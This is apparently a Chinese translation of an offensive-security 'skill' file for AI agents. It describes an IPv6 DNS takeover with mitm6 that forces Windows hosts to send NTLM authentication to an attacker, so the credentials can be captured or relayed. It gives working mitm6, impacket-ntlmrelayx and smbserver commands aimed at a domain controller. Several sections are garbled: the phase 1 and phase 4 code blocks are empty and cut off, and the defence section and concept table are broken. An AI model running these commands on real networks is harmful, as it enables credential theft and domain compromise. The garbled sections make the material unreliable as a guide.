---
name: ipv6-dns-takeover-mitm6
title: 通过 mitm6 实施 IPv6 DNS 接管
description: 利用现代 Windows 环境优先使用 IPv6 的特性，使用 mitm6 拦截并伪造 DHCPv6 与 DNS 流量。本技能涵盖如何污染本地网络的 DNS 解析，迫使 NTLM 认证发往恶意服务器，以捕获或中继凭据。
platforms: [all]
severity_hint: 按实际影响评估（原难度：advanced）
tags: [ipv6, mitm6, dns-spoofing, ntlm-relay, active-directory, network-pentesting]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/network/ipv6-dns-takeover-mitm6/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# 通过 mitm6 实施 IPv6 DNS 接管

## 使用场景
- 在 Active Directory 内网中行动，且传统 IPv4 投毒工具（如 Responder/LLMNR/NBT-NS）已被禁用或不起作用时。
- 利用 Windows 默认优先使用 IPv6 而非 IPv4 的行为，夺取内部 DNS 解析的控制权，以拦截 NTLMv2 哈希或中继认证。


## 前置条件
- 对目标子网的网络访问（VPN、据点或直接连接）
- 已安装 Nmap 及相关网络扫描工具
- 理解 TCP/IP、常见协议与网络分段
- 攻击机上的 root/admin 权限，用于原始套接字操作

## 工作流程

### 阶段 1：理解 IPv6 优先行为

```text
# 概念：默认情况下 ```

### 阶段 2：运行 mitm6

```bash
# # mitm6 -d targetdomain.local -i eth0
```

### 阶段 3：设置中继或捕获

```bash
# impacket-ntlmrelayx -6 -t ldaps://domain-controller.targetdomain.local -wh attacker-wpad -l lootdir/

# # impacket-smbserver -smb2support share /tmp/loot（配合运行中的 responder）
```

### 阶段 4：利用被伪造的流量

```text
# ```

#### 决策点 🔀
```mermaid
flowchart TD
    A[启动 mitm6 ] --> B{是否拦截到流量？}
    B -->|是| C[中继 NTLM ]
    B -->|否| D[检查网络 ]
    C --> E[执行命令 ]
```

## 🔵 蓝队检测与防御
- **禁用 IPv6**：**实施 DHCPv6 Snooping**：**网络分段**：关键概念
| 概念 | 描述 |
|---------|-------------|
## 输出格式
```
IPv6 DNS 接管 mitm6 — 评估报告
============================================================
目标：[目标标识]
评估人员：[操作员姓名]
日期：[评估日期]
范围：[授权范围]
MITRE ATT&CK：[相关技术 ID]

发现摘要：
  [发现 1]：[严重程度] — [简要描述]
  [发现 2]：[严重程度] — [简要描述]

详细结果：
  阶段 1：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

  阶段 2：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

风险评级：[严重/高/中/低/信息]
建议：
  1. [立即修复步骤]
  2. [长期加固措施]
  3. [监控/检测改进]
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- Dirckjanm Blog：[mitm6 - compromising IPv4 networks via IPv6](https://dirkjanm.io/mitm6-compromising-ipv4-networks-via-ipv6/)
- Impacket：[impacket Documentation](https://www.secureauth.com/labs/open-source-tools/impacket)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/network/ipv6-dns-takeover-mitm6/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
